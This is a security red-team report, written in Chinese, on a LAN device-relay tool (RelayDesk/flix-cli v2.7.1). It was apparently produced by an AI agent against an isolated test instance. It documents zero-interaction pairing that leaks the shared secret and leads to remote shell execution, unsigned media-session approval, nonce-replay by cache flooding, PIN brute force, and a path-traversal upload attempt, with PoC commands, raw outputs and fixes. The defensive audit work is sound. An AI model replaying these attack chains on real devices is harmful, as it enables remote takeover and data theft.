# RelayDesk v2.7.1 第二轮红队结论（攻击新防线本身）

- 审查对象：`F:\projects\flix-cli` main @ `58335e7`（v2.7.1，「HMAC 身份 + 令牌清理」安全加固版），**已上生产**
- 靶子：隔离实例（`APPDATA=F:\projects\flix-cli\.tmp\rt2-appdata`，`serve --device-port 18895 --api-port 18897 --web-port 18899 --no-announce --no-clip-sync`）
- 攻击来源：`10.10.200.54`（另一块网卡，服务端 `request.remote` 即此地址）、`192.168.237.7`（"受害者手机"记录地址）
- 生产实例（8891 / 18993 / 18998）**全程未触碰**：未 kill、未写库、未用其端口做实验；收尾已用只读连接核验生产 `pair_devices` 中无本切片指纹（见附录 C）
- 审查日期：2026-11-30
- 证据脚本：`.tmp/rt2-seed.py`、`.tmp/rt2-fakepeer.py`、`.tmp/rt2-poc.py`、`.tmp/rt2-web.py`、`.tmp/rt2-prodcheck.py`、`.tmp/rt2-daemon2.log`、`.tmp/rt2-fakepeer.log`

> 标注约定：**[Lead 已证]** = 主 Agent 已实测、本切片不再重复；**[新证]** = 本切片新增证据。本轮共 1 条严重、3 条高、3 条中、1 条中高、4 项确认清白。

> **基线说明（重要）**：本报告的攻击结论对 **HEAD `58335e7`（已发布 v2.7.1）** 成立——已用 `git show HEAD:src/flixcli/server.py` 复核：`media_session_post` 不调用 `_identify_peer`/`verify_headers`，`media_session.request` 无 capability 授权，`auto_pair_lan_enabled()` 默认 `True`。实测在 20:08–20:22 的隔离守护进程上完成（该进程 20:14:32 启动时加载的代码与 HEAD 一致）。**20:22 时 `git status` 显示 `server.py`/`media_session.py`/`config.py`/`cli.py`/`channel.py`/`tests/test_secure_channel.py` 被并发的其他 Agent 修改（+552/−89，非本切片所为，本切片只写 `.tmp/rt2-*` 与本报告）**，当前工作树已能看到 A/B 的修复雏形（media 路由改为 `_identify_peer(sensitive=True)` + `capability-not-granted`）。因此发布本报告前请按新工作树复核这几条是否已被修复；文中的行号/函数名以被测快照为准。


## 结论速览

| # | 攻击 | 实测 | 严重度 |
|---|---|---|---|
| A | `/webrtc/v1/session` `action=request` 完全绕过 HMAC（只查 `is_paired` + 可再分配 IP） | 有 secret 的 peer 无签名申请 `view+control` → 200；20 次并发 → 20 个 pending；TTL 到期也不回收 | **高** |
| B | 同端点 `action=decision` 同样只靠 IP，无验签 | 无签名 `approve` → 200 且 `state=approved`，媒体 token 由攻击者公钥派生 | **高**（Lead 指定验证点） |
| C | `autoPairLan` 默认开 → 同网段**零交互**配对并**明文 HTTP 下发共享密钥** → 签名 → RCE | 错配对码 `0000` 即自动配对；假 peer 在明文 body 里收到 secret；用该 secret 签名后 `rdShell` 真执行、PTY 101 回显 | **严重** |
| D | nonce 防重放是**全局** LRU（capacity=20000） | 己方 peer 20.7s 灌 20050 个合法签名 nonce 后，peer 原 nonce 被淘汰 → 重放同一请求 200 | **中高** |
| E | 密钥明文分发 | secret 在 `confirmPairDevice` 明文 body 里（无 TLS）；DB 明文；二维码 URI 明文含 4 位码与 model_token | **中** |
| F | `/web` 4 位 PIN | `/ws` 无限爆破，10000 个 PIN **4.9s** 复原真实 PIN；限流按 IP 可换源绕过；`/upload` 无大小上限（32MiB 一次成功） | **高**（开启 `--web-port` 时） |
| G | 有 secret 的 peer 剥掉 `X-Rd-*` 头降级 | `/bubble` 200、`/file` 200 落盘、`clipboard` intent 200；仅 `rdShell`/`PTY` 403 | **中** |
| H | 全量入口枚举 | 新发现 `/webrtc/sessions`、`/webrtc/signal`（旧信令面）**零鉴权**；`/group/v1/command` 未鉴权即可按 4 位群号枚举群与成员指纹 | **中高** |

---

## A. `/webrtc/v1/session` 的 `action=request` 没有验签，IP 被当成身份

**结论**：`media_session_post` 的 `request` 分支从未调用 `secure_channel.verify_headers`，只依次检查 `store.is_paired(peer)` 与 `peer_address(peer) == request.remote`。**只要知道一个已配对 fingerprint（announce/`/ping_v2` 上本来公开），且该设备的记录 IP 等于来源 IP、或该设备根本没有 IP 记录，就能无签名创建 pending 媒体会话**，甚至可以申请 `control`（远程控制）能力。

**PoC**（脚本 `.tmp/rt2-poc.py webrtc`）：
```
$sec='8a6dc6e7...b31c'; & .venv\Scripts\python.exe .tmp\rt2-poc.py webrtc
```
原始输出（节选）：
```
[A1 victim fp, recorded ip 192.168.237.7 -> ... UNSIGNED] HTTP 400 | {"ok": false, "error": "bad-json", "detail": "source-mismatch: source IP does not match paired device"}
[A2 victim fp, NO device row (no ip gate) -> ... UNSIGNED] HTTP 200 | {"ok": true, "action": "requested", "session": {"callId": "5d773997-...", "initiator": "0f0e0d0c-0b0a-4908-8706-050403020100", ... "state": "pending", "publicKey": "k9VGe2CL_..."}}
```
A3（**该 peer 有 secret，仍不需要签名**）：
```
A3 unsigned request from peer that HAS a secret -> 200 {"ok": true, "action": "requested", "session": {..., "requested": ["control", "view"], "state": "pending"}}
```
A4（DoS/无上限 pending，`spam 20`）：
```
    20/20 unsigned requests returned 200 and created pending sessions
    pending sessions now = 20  (PENDING_TTL=60s, purge is lazy)
```
A5（TTL 到期也不回收；`/api/media/sessions` 为本地观测口）：
```
--- waiting 65s for PENDING_TTL...
sessions still retained after TTL: 20
states: Counter({'expired': 20})
```

**影响面**：① 无签名即可让目标桌面出现"N 个远程会话请求"（列表项显示 `state · initiator[:12] · capabilities`，即受害者 fingerprint 前缀——`gui.py:4160-4170`，不是别名解析，也不弹窗，需运维手动点"批准观看"）；② `control` 能力可被无签名申请，一旦运维误批即等于远程控制；③ `sessions` dict 只增不删（`_purge` 只改 state），可无限膨胀 → 内存 + UI 干扰 DoS。**Lead 已证**的"把受害者记录 IP 改成攻击者地址 → 200"是本条的另一个触发条件（DHCP/ARP），此处不再重复，只补：**连 IP 记录都没有时（A2）IP 检查整条跳过**，且**有 secret 也照样免签（A3）**。

**建议**：`request`/`decision` 两个分支必须走 `_identify_peer(..., sensitive=True)`（或至少要求 `X-Rd-*` 有效签名）；pending 会话加全局上限 + 按 peer 限速，`_purge` 真正删除过期项（保留最近 N 条审计即可）。

**严重度：高**（配合 B 可把"申请+批准"都做成无签名；但与 C 的零交互 RCE 相比仍低一档）。

---

## B. `action=decision` 仍用旧式 IP 硬比较，完全绕过 HMAC（Lead 指定验证点）

**结论**：`decision` 分支用 `media_manager.peer_address(sender) != request.remote` 做唯一来源校验，**没有调用 `verify_headers`**。于是一个**持有共享密钥**的对端（按 v2.7.1 的规则本该强制签名）可以**完全不带签名**批准/拒绝一条 pending 会话，并在批准时塞入攻击者自己的 X25519 公钥 —— 之后 `accept_decision` 用它派生媒体 token，等于"批准的那一刻把画面交给攻击者"。

**PoC**（脚本 `.tmp/rt2-poc.py decision`）：
```
[B0 local /api/media/request] HTTP 200 | {"ok": true, "session": {"callId": "a0a55e24-...", "initiator": "dc0ccb2c-...", "receiver": "a1b2c3d4-...", "requested": ["view"], "state": "pending", "publicKey": "GtuO6U5y..."}}
[B1 decision approve UNSIGNED from recorded IP (peer has secret)] HTTP 200 | {"ok": true, "action": "approved", "session": {"callId": "a0a55e24-...", "approved": ["view"], "state": "approved", ...}}
    session state=approved approved=['view']
```
对照：同 peer 用伪造签名打 `/rd/v1/challenge` 得到严格 403（见 C2b），证明其它入口确实验签、**唯独媒体端点不验**。

**影响面**：pending 出站通话的批准/拒绝可被"同 IP 的任意主机"伪造；批准时公钥可替换为攻击者公钥（会话对称密钥由 `X25519(private_attacker, public_target)` + HKDF 派生，攻击者可自行算出同一 token），后续 offer/answer 的 HMAC token 不再是额外防线。触发条件是"本机正在向该 peer 发起投屏且攻击者与 peer 同 IP"（DHCP 回收、同 NAT、ARP 欺骗）。**Lead 已证的 B 半段（decision 只靠 IP）在此闭环**。

**建议**：与 A 同改——`decision` 强制签名，且 `publicKey` 必须在签名覆盖的 body 内（现在 body 参与摘要，只要验签即可保证完整性）。

**严重度：高**。

---

## C. 「配对 ≠ 授权」成立：`autoPairLan` 默认开 → 同网段零交互拿到合法密钥 → RCE（本轮最高危）

**结论**：`autoPairLan` 默认**开**（`store.auto_pair_lan_enabled() == true`），且自动配对的信任锚是**未签名的 `/ping_v2` 自报 fingerprint**（`server.py:874-923` `_auto_pair_verified`，代码注释自己承认"这不是身份证明"）。攻击者在同一私有网段起一个假 peer 应答 `/ping_v2`，用**错误配对码 `0000`** 发 `askPairDevice`，目标就会：自动配对 → 生成 256-bit secret → 通过**明文 HTTP** 的 `confirmPairDevice.extra.secret` 把密钥发给攻击者。攻击者随后用该密钥正确签名，即可执行 `rdShell`、开 PTY、申请屏幕/控制。**"配对成功"被直接当成"有权限执行"**——没有能力授权（capability authorization）这一步。

**PoC 全链路**（假 peer 绑定 `10.10.200.54:18896`，脚本 `.tmp/rt2-fakepeer.py`；攻击客户端 `.tmp/rt2-poc.py`）：

1) 零交互配对（配对码故意填错）：
```
[C1 askPairDevice (wrong code 0000, from 10.10.200.54)] HTTP 200 | {301: pair Device Null}
    paired=True recorded=[('10.10.200.54', 18896)] secret_in_db=[('8a6dc6e761a0d87d1117f9b583f6c42c0cad93f3ea58b5730d4e877c5cffb31c',)]
    secret leaked to fake peer over HTTP = 8a6dc6e761a0d87d1117f9b583f6c42c0cad93f3ea58b5730d4e877c5cffb31c
    db secret == leaked secret : True
```
假 peer 侧原文（**明文 HTTP body**，无 TLS）：
```
POST /intent from=10.10.200.54 body=b'{"deviceId":"dc0ccb2c-...","bubbleId":"","action":"confirmPairDevice","extra":{"verifyDevice":"dc0ccb2c-...","verifyCode":"5958","accept":true,"secret":"8a6dc6e7...b31c"}}'
```
2) 用偷到的 secret 证明密钥有效 / 伪造签名被拒：
```
[C2 /rd/v1/challenge (signed with harvested secret)] HTTP 200 | {"ok": true, "fingerprint": "dc0ccb2c-732f-4bf4-a9cf-82dd5b6fed3a"}
[C2b same request, forged signature] HTTP 403 | {"ok": false, "error": "bad-signature", "detail": "signature does not match the paired secret"}
```
3) **远程命令执行**（与 Lead 已证的"有密钥可 RCE"同一路径，本处补齐"密钥是零交互拿到的"）：
```
[C3 POST /intent rdShell (signed, zero-interaction pair)] HTTP 200 | {"ok": true, "id": "rt2-shell-...", "exit": 0, "stdout": "thewang\\陶鑫旺\r\nTheWang\r\nRT2-PWNED\r\n", "stderr": "", "truncated": false, "timeout": false, "durationMs": 547}
```
4) **交互式 PTY**（Lead 侧因 GET 签名写法得 403；按协议 path=/shell/pty、GET 用空 body 摘要即可通过）：
```
[C4 pty] upgraded, status=101
[C4 pty] output -> '...F:\\projects\\flix-cli>\x1b[2;22Hecho RT2-PTY-PWNED...RT2-PTY-PWNED\r\n...'
```
5) 同链路申请屏幕/控制：`requested: ["control", "view"]`（见 A3）。

**配置核实**：`store.auto_pair_lan_enabled()` 默认 true；`auto_connect_enabled(fp)` 默认 true；触发条件只有 `_is_private_remote(remote)`（RFC1918/链路本地）+ `_peer_answered_at`（假 peer 自答 `/ping_v2` 即满足）。不需要用户任何点击，也不需要配对码。

**影响面**：同一 Wi-Fi/办公网内**任意主机** → 零交互获得合法密钥 → 远程执行命令（当前用户权限）、交互式 shell、屏幕共享/控制、读写剪贴板/文件。这是"配对即授权"的直接后果，也是本轮唯一**严重**级：前置条件只是"能访问目标设备端口"，而该端口对所有 LAN 开放（`0.0.0.0:8891/18895`）。

**建议**（优先级最高）：① `autoPairLan` 默认改 **false**；② 自动配对**不得**下发共享密钥（密钥只能经人工确认/带外核对后交换）；③ 配对请求必须带一次性配对码校验或 PAKE（SPAKE2/SRP），不能以 `/ping_v2` 自报指纹作为信任锚；④ 配对成功后仍需按设备/能力授权（见第 5 条优先级）。

**严重度：严重（Critical）**。

---

## D. nonce 防重放是全局 LRU，任一合法 peer 可挤掉别人的 nonce 后重放

**结论**：`NonceCache` 容量 20000、**全局一份**（不按 peer 配额），LRU 淘汰最旧项。nonce 记录发生在验签**之后**，所以灌缓存必须持有一条合法密钥——但 C 已证明"拿到一条合法密钥"零难度。因此**己方 peer 可把别的 peer 正在生效的 nonce 挤出去**，让被截获的请求在 300s 时间窗内重放成功。

**PoC**（脚本 `.tmp/rt2-poc.py replay <secret> 20050`）：
```
[D1 first use of nonce (peer A)] HTTP 200 | {"ok": true, "fingerprint": "dc0ccb2c-..."}
[D2 immediate replay (must 403 replayed-nonce)] HTTP 403 | {"ok": false, "error": "replayed-nonce", "detail": "nonce bf20b3c0d595… was already used"}
    flood: 20050/20050 signed requests accepted in 20.7s (NonceCache capacity=20000, global LRU)
[D3 replay of D1 nonce after 20k+ eviction (age < 300s)] HTTP 200 | {"ok": true, "fingerprint": "dc0ccb2c-..."}
```
（D1→D3 间隔约 21s，远小于 `TIMESTAMP_WINDOW_S=300`。）

**影响面**：任何有合法密钥的对等端都能在 ~21s 内清掉任意旧 nonce；攻击者截获一条签名请求（LAN 嗅探/同主机日志）后，只需先灌 20k 个自己的合法请求，即可在 5 分钟窗口内原样重放（例如重复执行一次 `rdShell`、重复一次 `/file` 上传、重复一条消息）。防重放退化为"20k 请求的成本"。

**建议**：按 `(fingerprint)` 分桶并给每桶配额（例如每 peer 512 + 时间窗清理），或直接用"保留 300s 内全部 nonce、按 ts 过期删除"（内存可控：每 peer 每 5 分钟请求数远小于此）；淘汰绝不能跨 peer。

**严重度：中高**。

---

## E. 密钥明文分发：无 TLS、响应体明文、DB 明文、二维码明文

**结论**：v2.7.1 的共享密钥在**明文 HTTP** 通道上以 body 字段下发（`confirmPairDevice.extra.secret` / `askPairDevice` 成功响应体 `{0: success, secret: ...}`），无 TLS、无加密封装、无带外信道校验；落盘在 SQLite `pair_secrets.secret` 明文列；二维码 URI 里还带着 4 位配对码与 `model_token`。

**证据**：
1) 明文下发明文（见 C 的假 peer 日志）：`... "secret":"8a6dc6e7...b31c"`，HTTP 明文请求体，无 TLS 握手。
2) 无 TLS：`grep -n 'ssl_context|certfile' src/flixcli/*.py` → 无命中；监听 `web.TCPSite(runner, "0.0.0.0", port)`（`server.py:1422`）与 `_webgw.TCPSite(..., 0.0.0.0, web_port)` 均为明文 HTTP。
3) 落盘明文：
```
[('a1b2c3d4-e5f6-47a8-9b0c-d1e2f3a4b5c6', '8a6dc6e7...b31c')]
```
4) 二维码/URI 明文（`flix qrcode` / `GET /api/pair-link`）：
```
relaydesk://pair?fp=dc0ccb2c-...&ip=10.10.200.54&port=18895&code=5958&model_base=http%3A%2F%2F10.10.200.54%3A18993&model_token=<明文令牌>
```
**影响面**：同网段嗅探（交换机镜像/ARP 欺骗/无线监听）、任何中间人、以及"能看到二维码/URI 的人"都能拿到密钥或配对码；拿到密钥即等于 C 的 RCE 权限。本机内部两端点都在同一主机，**无法在单机验证真实网卡嗅探**（流量走 loopback，不上网卡）——这一点明确标注为"构造性事实 + 明文抓包"，不作"已嗅探成功"的过度声明。

**建议**：配对密钥交换改用 PAKE（SPAKE2/SRP）或先经带外信道（二维码只放一次性公钥指纹，不放码）交换；至少给设备通道上 TLS（自签 + 指纹固定）或对 secret 用一次性 DH 封装；`pair_secrets` 加密落盘（DPAPI/Keychain）；二维码不放 `model_token`。

**严重度：中**（若按"同网段嗅探即可 RCE"的威胁模型，配合 C 可升为高）。

---

## F. `/web` 4 位 PIN：限流只覆盖 3 个入口，`/ws` 可无限爆破，4.9 秒复原 PIN

**结论**：PIN 限流（10 次/300s，按 `request.remote`）**只**存在于 `validate`、`app_page`、`devices_json`、`send_post`；`ws_handler`、`upload`、`group_*` 只调用 `authorized()`，**从不检查 `throttled()`**。于是同一被限流的来源仍可对 `/ws?pin=` 无限尝试，10000 个 4 位 PIN 全空间 4.9 秒跑完并复原真实 PIN（服务端对错误 PIN 401、对正确 PIN 走通鉴权后对非 upgrade GET 返回 400，差异明显）。限流还是**按 IP** 的，换一个源地址即清零。

**PoC**（`.tmp/rt2-web.py throttle` / `brute` / `upload`，web 端口 18899）：
```
[F1 /validate-code x13 from 10.10.200.54] [401, 401, 401, 401, 401, 401, 401, 401, 401, 401, 429, 429, 429]
[F1b GET /0000 from throttled source] HTTP 302 Location=/
[F2 /ws?pin=xxxx x15 from the SAME throttled source] [401, 401, ..., 401]        # 15 次全 401，无 429
[F3 /validate-code from SECOND source 192.168.237.7->http://192.168.237.7:18899] HTTP 401   # 换 IP 即绕过
[F4 brute-force via /ws?pin=] tried 10000 PINs in 4.9s (2046/s), recovered PIN=7937 (expected 7937)
```
拿到 PIN 后：
```
[F7 /upload filename=../../../rt2-evil.txt] HTTP 200 {"ok": true, "saved": [{"name": "..%2F..%2F..%2Frt2-evil.txt", "size": 1, "path": "C:\\Users\\...\\Downloads\\..%2F..%2F..%2Frt2-evil.txt"}]}
[F8 /upload 32MiB (no size cap)] HTTP 200 {"ok": true, "saved": [{"name": "rt2-32mb.bin", "size": 33554432, ...}]} in 0.1s
[F9 /upload wrong pin] HTTP 401
```
- 路径遍历：**清白**——multipart filename 被 `os.path.basename` + `dest.parent == dest_dir` 双重校验，`../` 被百分号编码成字面文件名留在 `Downloads` 内。
- 大小上限：**无**（32MiB 直接落盘成功；`request.multipart()` 流式写，没有 `client_max_size`）。
- PIN 进入 URL path（`GET /<pin>`，页面再用 `/devices?pin=`、`/ws?pin=`、`/upload?pin=`）→ 浏览器历史/Referer/代理日志；PIN 还明文存在 prefs 并在启动时打印：`[flixd] web send page on http://0.0.0.0:18899  PIN: 7937`。wire-log 中间件只覆盖设备通道，不覆盖 web 端口。

**影响面**：开启 `--web-port` 后，同一 LAN 内任意主机可在数秒内拿到 PIN，进而：读设备列表/群、向任意设备/群发消息、转发任意文件、把任意大小文件写进目标 `Downloads`（磁盘填充）、劫持 web 会话（`/ws` 推送文本进目标库）。**"10 次锁 5 分钟"是装饰性的**。

**建议**：`ws_handler`/`upload`/`group_*` 全部补 `throttled()`；限流改"全局失败计数 + 每 IP 计数"双桶，并对失败请求做固定延迟；PIN 改为 6–8 位或一次性 token，放进 Header/Cookie 而非 URL path；`/upload` 加 `client_max_size`（如 256MiB）与剩余磁盘检查；PIN 不再打印到日志/终端。

**严重度：高（开启 `--web-port` 时）；默认不开则为 0**。

---

## G. 降级攻击：有 secret 的 peer 剥掉 `X-Rd-*` 头，基础通道回落到"IP 即身份"

**结论**：`_identify_peer` 只在 `sensitive=True` 的入口强制签名。**即使该 peer 有共享密钥**，只要来源 IP 等于记录地址，`/bubble`、`/file`、`clipboard` intent（以及 groupSync/agent）都会接受**完全无签名**的请求；只有 `rdShell` 与 `/shell/pty` 返回 403。这等于"签名层可被无效化"：任何与目标设备同 IP 的主机（DHCP 回收、同 NAT、ARP 欺骗、本机其它进程）无需密钥即可写消息、写文件、写剪贴板。

**PoC**（`.tmp/rt2-poc.py unsigned <secret>` / `unsignedfile <secret>`）：
```
[G1 /bubble unsigned from recorded IP (peer HAS secret)] HTTP 200 | received bubble
[G2 /intent rdShell unsigned (sensitive route)] HTTP 403 | missing-signature: missing signature header(s) X-Rd-Fp,X-Rd-Ts,X-Rd-Nonce,X-Rd-Sig; ... this route requires a signed request (expected=10.10.200.54 remote=10.10.200.54)
[G3 GET /shell/pty unsigned (sensitive route)] HTTP 403 | {"error": "source-mismatch", "detail": "missing-signature: ..."}
[G4 file bubble UNSIGNED] HTTP 200 | received bubble
[G5 POST /file UNSIGNED (peer has secret)] HTTP 200 | ok          # 落盘 C:\Users\...\Downloads\rt2-unsigned-write.txt (65 B)
[G6 clipboard intent UNSIGNED] HTTP 200 | {0: success}
```
服务端日志同时留痕：`[trust] unsigned request rejected fp=... route=/intent sensitive=True`、`route=/shell/pty sensitive=True`（仅这两条被拒）。

**影响面**：v2.7.0 的"任意文件写"在新版里仍可用，只是条件从"知道 fingerprint"收紧为"来源 IP 等于记录地址"。加上 A/B 的"IP 即身份"，说明新防线的**授权粒度仍落在 IP 上**，HMAC 只是敏感通道的补丁。

**建议**：统一"有 secret 就必须签名"（无 secret 的老配对单独标记为 legacy，只允许只读/提示重配），不要在 basic 通道保留 IP 快路径；`/file` 的完整性校验也应在签名模式下覆盖 size（现在用空 body 摘要）。

**严重度：中**。

---

## H. 全量入口清单（含 Lead 未列出的旧信令面）

### H.1 设备通道（`0.0.0.0:8891/18895`，`server.py` + `webrtc.py` 子应用）

| 路径 | 谁在调 | 验签 | 查配对 | 查能力授权 | 无签名时会怎样 | 备注 |
|---|---|---|---|---|---|---|
| `POST /ping_v2` | 发现/配对 | ❌ | ❌ | ❌ | 200 返回自己的 deviceModal | 自报身份；**自动配对的信任锚**（C 根因） |
| `POST /rd/v1/challenge` | 发现层证明持有密钥 | ✅ HMAC（需已存 secret） | 隐式（按 `X-Rd-Fp` 取 secret） | ❌ | 403 `unknown-peer-secret` / `bad-signature` / `replayed-nonce` | **清白**，本轮 D 提的 LRU 问题在此端点被放大 |
| `POST /webrtc/v1/session` `request` | 媒体 | ❌ | ✅ `is_paired` | ❌（只查 capabilities 合法） | **200 + pending**，可申请 `control` | **A：高** |
| `POST /webrtc/v1/session` `decision` | 媒体 | ❌ | ✅ + IP | ❌ | **200 approved/denied**，公钥可替换 | **B：高** |
| `POST /webrtc/v1/signal` | 媒体信令 | ✅ 会话 token HMAC + IP | ✅ session approved | token 隐含 | 403 `bad-auth`/`source-mismatch` | **清白**（媒体内层防线是好的） |
| `GET/POST /webrtc/sessions`、`/webrtc/signal`（`make_signal_app`，挂 `/webrtc`） | 旧 flixcli↔flixcli 信令面 | ❌ | ❌ | ❌ | **200 列出全部信令会话 / 200 注入任意 `from` 的 offer/answer/ice/hangup** | **H 新发现：中高**；会话表无上限、无 TTL（内存 DoS），身份可伪造 |
| `POST /group/v1/command` | 群发现 | ❌ | ❌ | ❌ | `action=resolve` + 4 位群号 → **200 返回 groupId/群名/全部成员指纹** | **H 新发现：中**；可 1 万次枚举所有群（未鉴权、未限流） |
| `POST /bubble` | 消息/文件气泡 | 有 secret 时：验签优先，**无头则 IP 快路径** | ✅ | ❌ | 200（G1），可写消息/预置文件行 | **G：中** |
| `POST /intent` | 多动作复合入口 | 按 action：`rdShell` 敏感=强制签名；clipboard/groupSync/agent/pair = 非敏感 | ✅（pair 分支另有 IP/码） | ❌ | rdShell 403；clipboard 200（G6）；groupSync/agent 200 | **G：中**；`/intent` 内的动作矩阵是最大的授权黑洞 |
| `GET /shell/pty` | 交互 PTY（WS 升级） | ✅ 敏感（有 secret 必须签名） | ✅ | ❌ | 403 | **清白**（本轮 C4 用正确签名 101 通过） |
| `POST /file` | 流式上传 | 非敏感：验签或 IP 快路径 | ✅（`share_id` 行内 sender） | ❌ | 200 写入 `Downloads`（G5） | **G：中** |
| `* /{tail:.*}` | — | — | — | — | 404 | — |

### H.2 Web 发送页（`0.0.0.0:<--web-port>`，`webapp.py`）

| 路径 | 鉴权 | 限流 | 无凭据时 | 备注 |
|---|---|---|---|---|
| `GET /` | 无 | 无 | 200 PIN 输入页 | 正常 |
| `POST /validate-code` | 4 位 PIN | ✅ 10/300s 按 IP | 401 → 429 | 可换 IP 绕过（F3） |
| `GET /<pin>` | PIN 在 path | ✅ 但先 `throttled` | 302 → `/` | **PIN 进 URL/历史** |
| `GET /devices` | query `pin` | ✅ | 401/429 | 设备枚举 |
| `POST /send` | body `pin` | ✅ | 401/429 | 可向任意设备/群发消息 |
| `GET /ws?pin=` | query `pin` | ❌ **不检查 throttle** | 401 | **F4：4.9s 爆破全空间** |
| `POST /upload?pin=` | query `pin` | ❌ **不检查 throttle** | 401 | **F8：无大小上限**；路径遍历已防护 |
| `GET /group`、`/group/json`、`/group/{gid}`、`/group/{gid}/data` | query `pin` | ❌ **不检查 throttle** | 302/401 | 与 `/ws` 同类爆破面 |

### H.3 桌面 API（`127.0.0.1:<--api-port>`，`desktop_api.py`，生产 18998）

41 个路由（`/api/overview`、`/api/devices`、`/api/media/*`、`/api/adb/*`、`/api/pair*`、`/api/send-*`、`/api/webrtc/*` 等）**全部**受 `_localhost_guard` 中间件保护：要求 `Host ∈ {127.0.0.1, localhost, ::1}`，有 `Origin` 时也必须是 loopback。**清白**，实测：
```
Host= evil.example:18897     -> 403 {"error": "forbidden host"}
Host= 127.0.0.1 Origin=http://evil.example -> 403 {"error": "forbidden origin"}
CSRF-shape POST foreign Origin          -> 403 {"error": "forbidden origin"}
10.10.200.54:18897 reachable=False      # 只监听 127.0.0.1
```
> 注：`/webrtc` 旧信令子应用挂在**设备通道**（0.0.0.0），不在桌面 API 上，因此不受该 guard 保护——见 H.1 的零鉴权项。

### H.4 结论：还有哪些入口没接验签（确定清单）

**完全无任何鉴权（LAN 可达）**：`/ping_v2`（设计如此）、`/webrtc/v1/session`（A/B）、`/webrtc/sessions`、`/webrtc/signal`、`/group/v1/command`。
**有 secret 但对无签名请求妥协**：`/bubble`、`/file`、`/intent` 的非敏感动作（clipboard/groupSync/agent）。
**已正确验签**：`/rd/v1/challenge`、`/webrtc/v1/signal`、`/shell/pty`、`/intent` 的 `rdShell`、`/file` 的签名模式（当签名头存在时）。
**Web PIN 面**：`/ws`、`/upload`、`/group*` 缺限流；PIN 本身强度不足。
**桌面 API**：干净（loopback + Host/Origin）。

---

## 确认清白项（附证据，避免下一轮重复挖）

1. **`/rd/v1/challenge` 真验签**：伪造签名 403 `bad-signature`，重放 403 `replayed-nonce`（D2），无 secret 403 `unknown-peer-secret`。
2. **`/webrtc/v1/signal` 有会话级 HMAC**：`verify_signal` 校验 token HMAC + seq + nonce + `source-mismatch`（`media_session.py:271-301`），本轮未找到绕过；媒体真正的信令面比 `request/decision` 严格。
3. **`/file` 路径遍历已修**：`../` 被编码成字面名，落点被限制在 `save_dir`（F7）。
4. **桌面 API 远程不可达 + CSRF 防护**（H.3 三条 403 + 连接失败）。
5. **wire-log 抹掉了签名**：`X-Rd-Sig: '***'`、body 只留 sha256 摘要，key 泄露面较 v2.7.0 缩小（`_redact_headers`）。
6. **`--no-announce` 已生效**（v2.7.0 的缺陷已修）：本轮隔离实例未向外公告（但它的发现循环仍会主动 `ping_v2`/`askPairDevice` 生产设备，见附录 C 注意项）。

---

## 按修法优先级排序的 5 条

1. **干掉 `autoPairLan` 的零交互密钥下发**（C）：默认关；自动配对不得生成/下发 secret；以一次性配对码或 PAKE 取代"`/ping_v2` 自报指纹"作为信任锚。**这是唯一"同网段即可 RCE"的路径。**
2. **`/webrtc/v1/session` 的 `request`/`decision` 强制签名 + 能力授权**（A/B）：复用 `_identify_peer(sensitive=True)`；`control` 能力必须单独显式批准；pending 会话加全局上限并及时删除过期项。
3. **取消"有 secret 却可无签名 + IP 即身份"的降级**（G + A/B 的共同根因）：basic 通道也验签；无密钥老配对只能只读或强制重配；IP 只允许用作**路由缓存**，永不作为授权依据。
4. **nonce 防重放改成按 peer 分桶 + 时间窗清理**（D）：禁止跨 peer 淘汰，容量配额按 peer；否则 20k 请求即可让任意截获请求在 300s 内重放。
5. **`/web` PIN 面加固**（F）+ **旧信令面收口**（H）：`/ws`/`/upload`/`/group*` 补限流（全局+每 IP），PIN 升到 6–8 位且不进 URL、不打印；`/upload` 加大小上限；删除或给 `/webrtc/sessions`、`/webrtc/signal`、`/group/v1/command` 加鉴权（它们目前完全开放）。

---

## 附录 A：复现环境

```powershell
# 1) 隔离状态（绝不碰生产 %APPDATA%\flixcli）
$env:APPDATA='F:\projects\flix-cli\.tmp\rt2-appdata'
& .venv\Scripts\python.exe .tmp\rt2-seed.py          # 本机身份 + 受害者/攻击者设备行
# 2) 隔离守护进程（18895 设备通道 / 18897 桌面 API / 18899 web；--no-announce 防污染生产）
$env:FLIX_WIRE_LOG='F:\projects\flix-cli\.tmp\rt2-wire.log'
& .venv\Scripts\flix.exe serve --device-port 18895 --api-port 18897 --web-port 18899 --no-announce --no-clip-sync
# 3) 假 peer（另一个本地 IPv4 = "另一台主机"）
& .venv\Scripts\python.exe .tmp\rt2-fakepeer.py 18896
# 4) 攻击序列（均从 10.10.200.54 发起）
& .venv\Scripts\python.exe .tmp\rt2-poc.py autopair
& .venv\Scripts\python.exe .tmp\rt2-poc.py challenge <从假 peer 日志偷到的 secret>
& .venv\Scripts\python.exe .tmp\rt2-poc.py shell <secret>
& .venv\Scripts\python.exe .tmp\rt2-poc.py pty <secret>
& .venv\Scripts\python.exe .tmp\rt2-poc.py webrtc / spam 20 / decision <secret> / unsigned <secret> / unsignedfile <secret> / replay <secret> 20050
& .venv\Scripts\python.exe .tmp\rt2-web.py throttle / brute / upload <pin>
```

## 附录 B：时间线与清理

- 实例端口：18895（设备通道）、18897（桌面 API，仅 loopback）、18899（web）、18896（假 peer）。未使用生产 8891/18993/18998，也未使用 Lead 的 18893/18894。
- 收尾：kill 仅命令行含 `1889x` 的自己进程；`Remove-Item .tmp\rt2-appdata`；删除 PoC 写入用户 `Downloads` 的测试文件（`rt2-32mb.bin`、`rt2-unsigned-write.txt`、字面名遍历文件）。生产进程（PID 33480/44320）未触碰。

## 附录 C：生产未触碰核验（只读）

```
prod db: C:\Users\UserX\AppData\Roaming\flixcli\db.sqlite True
OUR_FP in pair_devices: []
OUR_FP in persistence_devices: []
pair_devices count: (15,)
```
> 注意（告知 Lead）：即使 `--no-announce` 生效，隔离实例的**发现/自动连接循环仍会主动**向同网段发现的生产实例（`4c4ca286`@8891、`d8c6383e`@18991）发 `ping_v2` / `askPairDevice`（`--no-announce` 只禁自己的公告，不禁出站探测）。只读核验确认生产 `pair_devices` 未增加本切片指纹；若后续并行跑隔离实例，建议用 `--multicast-if` + 防火墙只放行靶场网段，或先关 `autoConnect`。
